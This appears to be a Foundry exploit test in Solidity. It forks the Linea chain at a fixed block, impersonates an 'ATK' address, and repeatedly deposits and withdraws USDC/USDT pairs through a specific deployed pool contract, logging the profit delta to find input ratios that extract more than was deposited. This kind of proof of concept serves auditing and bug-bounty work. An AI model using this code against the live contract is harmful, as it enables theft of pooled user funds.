// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
interface IERC20r { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); }
interface IPCLr {
    function depositPair(uint256,uint256,bool) external;
    function withdrawAll() external returns (uint256);
    function withdrawPair(uint256,bool,uint256,uint256) external returns (uint256,uint256);
    function balanceOf(address,uint256) external view returns (uint256);
}
contract EX53Opt3 is Test {
    uint256 constant PIN = 32957423;
    address constant ATK = address(0x1234567890AbcdEF1234567890aBcdef12345678);
    address constant USDC = 0x176211869cA2b568f2A7D4EE941E073a821EE1ff;
    address constant USDT = 0xA219439258ca9da29E9Cc4cE5596924745e12B93;
    address constant PCL = 0x7811D7B33747F854cf918b9b64Ee4531944467C0;
    function setUp() public { vm.createSelectFork("https://rpc.linea.build", PIN); }
    function runPair(uint256 a0,uint256 a1) internal returns (int256 delta) {
        uint256 snap=vm.snapshotState();
        deal(USDC,ATK,a0,false); deal(USDT,ATK,a1,false);
        vm.startPrank(ATK);
        IERC20r(USDC).approve(PCL,type(uint256).max); IERC20r(USDT).approve(PCL,type(uint256).max);
        (bool ok,)=PCL.call(abi.encodeWithSignature("depositPair(uint256,uint256,bool)",a0,a1,true));
        if(ok){
            uint256 sh=IPCLr(PCL).balanceOf(ATK,1);
            if(sh>1) PCL.call(abi.encodeWithSignature("withdrawPair(uint256,bool,uint256,uint256)",sh-1,true,0,0));
            PCL.call(abi.encodeWithSignature("withdrawAll()"));
            uint256 u=IERC20r(USDC).balanceOf(ATK); uint256 t=IERC20r(USDT).balanceOf(ATK);
            delta=int256(u+t)-int256(a0+a1);
        } else { delta=-888888888; }
        vm.stopPrank(); vm.revertToState(snap);
    }
    function test_Fine() public {
        for(uint a0=8e6; a0<=16e6; a0+=1e6){
            int256 d=runPair(a0, 500e6-a0);
            emit log_named_uint("total500_a0",a0); emit log_named_int("  delta",d);
        }
        for(uint a0=8e6; a0<=16e6; a0+=2e6){
            int256 d=runPair(a0, 497e6-a0);
            emit log_named_uint("total497_a0",a0); emit log_named_int("  delta",d);
        }
        for(uint a0=8e6; a0<=16e6; a0+=2e6){
            int256 d=runPair(a0, 495e6-a0);
            emit log_named_uint("total495_a0",a0); emit log_named_int("  delta",d);
        }
    }
}
